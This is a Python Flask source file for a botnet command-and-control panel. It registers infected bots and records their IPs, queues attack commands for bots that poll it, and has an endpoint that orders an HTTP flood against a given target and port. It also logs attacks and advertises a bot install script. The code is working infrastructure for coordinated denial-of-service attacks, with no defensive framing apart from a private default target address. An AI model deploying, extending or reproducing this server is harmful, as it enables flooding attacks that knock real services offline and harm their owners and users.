from flask import Flask, request, jsonify
import datetime
import json

app = Flask(__name__)

# Registered bots storage
bots = {}
attack_log = []

# Current command queue
command_queue = {
    "cmd": "idle",
    "target": "",
    "port": "",
    "duration": 0
}

@app.route('/')
def index():
    return '''
    <html>
    <head><title>C2 Control Panel</title></head>
    <body style="background:#111;color:#f00;font-family:monospace;padding:20px">
        <h1>Botnet C2 Control Panel</h1>
        <p>Active Bots: ''' + str(len(bots)) + '''</p>
        <hr>
        <h3>Endpoints:</h3>
        <p>GET  /bots              — list all registered bots</p>
        <p>POST /register          — bot registers itself</p>
        <p>GET  /cmd               — bot polls for command</p>
        <p>POST /cmd/set           — operator sets command</p>
        <p>GET  /cmd/flood         — trigger HTTP flood</p>
        <p>GET  /log               — view attack log</p>
        <p>GET  /bot.sh            — bot install script</p>
    </body>
    </html>
    '''

# Bot registers itself with C2
@app.route('/register', methods=['POST'])
def register():
    data = request.json
    bot_id = data.get('id', 'unknown')
    bots[bot_id] = {
        "id": bot_id,
        "ip": request.remote_addr,
        "device_type": data.get('device_type', 'unknown'),
        "registered_at": str(datetime.datetime.now()),
        "last_seen": str(datetime.datetime.now())
    }
    attack_log.append({
        "event": "bot_registered",
        "bot_id": bot_id,
        "ip": request.remote_addr,
        "time": str(datetime.datetime.now())
    })
    print(f"[+] New bot registered: {bot_id} from {request.remote_addr}")
    return jsonify({"status": "registered", "id": bot_id, "cmd": command_queue})

# Bot polls for current command
@app.route('/cmd', methods=['GET'])
def get_cmd():
    bot_id = request.args.get('id', 'unknown')
    if bot_id in bots:
        bots[bot_id]['last_seen'] = str(datetime.datetime.now())
    return jsonify(command_queue)

# Operator sets attack command
@app.route('/cmd/set', methods=['POST'])
def set_cmd():
    data = request.json
    command_queue['cmd'] = data.get('cmd', 'idle')
    command_queue['target'] = data.get('target', '')
    command_queue['port'] = data.get('port', '80')
    command_queue['duration'] = data.get('duration', 30)
    attack_log.append({
        "event": "command_issued",
        "command": command_queue.copy(),
        "time": str(datetime.datetime.now())
    })
    print(f"[+] Command set: {command_queue}")
    return jsonify({"status": "command set", "queue": command_queue})

# Shortcut to trigger flood
@app.route('/cmd/flood', methods=['GET'])
def trigger_flood():
    target = request.args.get('target', '172.20.0.30')
    port = request.args.get('port', '80')
    duration = request.args.get('duration', '30')
    command_queue['cmd'] = 'flood'
    command_queue['target'] = target
    command_queue['port'] = port
    command_queue['duration'] = int(duration)
    return jsonify({
        "status": "flood command issued",
        "target": target,
        "active_bots": len(bots)
    })

# View all registered bots
@app.route('/bots', methods=['GET'])
def list_bots():
    return jsonify({
        "active_bots": len(bots),
        "bots": bots,
        "current_command": command_queue
    })

# View attack log
@app.route('/log', methods=['GET'])
def view_log():
    return jsonify({
        "total_events": len(attack_log),
        "log": attack_log
    })

if __name__ == '__main__':
    print("[*] C2 Server starting on port 8080")
    app.run(host='0.0.0.0', port=8080, debug=False)
